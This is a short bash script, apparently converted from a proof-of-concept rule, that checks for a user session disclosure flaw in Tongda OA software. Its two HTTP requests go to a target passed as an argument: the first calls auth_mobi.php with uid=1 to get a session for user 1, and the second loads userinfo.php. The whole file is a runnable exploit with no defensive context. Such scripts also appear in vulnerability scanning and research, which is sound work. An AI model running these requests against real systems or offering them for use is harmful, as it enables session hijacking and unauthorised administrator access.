#!/bin/bash
# Converted from pocs\tongda-user-session-disclosure.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/mobile/auth_mobi.php?isAvatar=1&uid=1&P_VER=0"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe POST "$1/general/userinfo.php?UID=1"
